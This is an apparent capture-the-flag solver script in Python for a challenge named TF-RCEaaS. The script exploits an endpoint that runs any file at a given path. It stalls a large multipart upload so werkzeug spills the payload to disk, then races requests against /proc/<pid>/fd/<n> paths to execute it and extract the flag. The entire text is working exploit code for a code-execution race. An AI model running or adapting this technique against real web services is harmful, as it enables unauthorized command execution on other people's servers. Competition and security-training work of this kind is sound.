#!/usr/bin/env python3
"""Solver for TF-RCEaaS.

`/load?cmd=<path>` copies the file at <path>, chmods it, runs it, and returns its
stdout. We can't guess the random /tmp name an upload gets, but a large, slow
multipart upload makes werkzeug spill the uploaded part to a temp file that the
worker holds open. While that upload hangs, the file is readable at
/proc/<worker_pid>/fd/<n>, so we race /load against those paths to copy and run
our payload (`solve.sh`, which cats the flag; padded past werkzeug's 500 KB
spool threshold so it lands on disk).

Usage:
    python3 solve.py                 # 127.0.0.1:22028
    python3 solve.py HOST PORT
"""

import re
import socket
import sys
import time

import requests

HOST = sys.argv[1] if len(sys.argv) >= 3 else "127.0.0.1"
PORT = int(sys.argv[2]) if len(sys.argv) >= 3 else 22028
BOUNDARY = "----tfaasRACEboundary"
FLAG_RE = re.compile(r"CYBLTZ2026\{[^}]*\}")

with open(f"{sys.path[0]}/solve.sh", "rb") as fh:
    payload = fh.read()

part_head = (
    f"--{BOUNDARY}\r\n"
    'Content-Disposition: form-data; name="file"; filename="main"\r\n'
    "Content-Type: application/octet-stream\r\n\r\n"
).encode()
part_tail = f"\r\n--{BOUNDARY}--\r\n".encode()
body_len = len(part_head) + len(payload) + 50_000_000 + len(part_tail)
request_head = (
    f"POST / HTTP/1.1\r\n"
    f"Host: {HOST}:{PORT}\r\n"
    f"Content-Type: multipart/form-data; boundary={BOUNDARY}\r\n"
    f"Content-Length: {body_len}\r\n"
    f"Connection: close\r\n\r\n"
).encode()


def attempt(window=20.0):
    s = socket.create_connection((HOST, PORT), timeout=10)
    s.sendall(request_head)
    s.sendall(part_head)
    s.sendall(payload)
    deadline = time.time() + window
    time.sleep(2)
    pid, fd = 5, 3
    try:
        while time.time() < deadline:
            try:
                s.sendall(b"\x00")
            except (BrokenPipeError, OSError):
                return None
            fd += 1
            if fd > 25:
                fd = 3
                pid += 1
                if pid > 20:
                    pid = 5
            try:
                r = requests.get(
                    f"http://{HOST}:{PORT}/load",
                    params={"cmd": f"/proc/{pid}/fd/{fd}"},
                    timeout=5,
                )
            except requests.RequestException:
                continue
            m = FLAG_RE.search(r.text)
            if m:
                return m.group(0)
            time.sleep(0.01)
    finally:
        s.close()
    return None


def main():
    for _ in range(10):
        flag = attempt()
        if flag:
            print(flag)
            return
    print("no flag recovered; re-run (timing race)", file=sys.stderr)
    sys.exit(1)


if __name__ == "__main__":
    main()
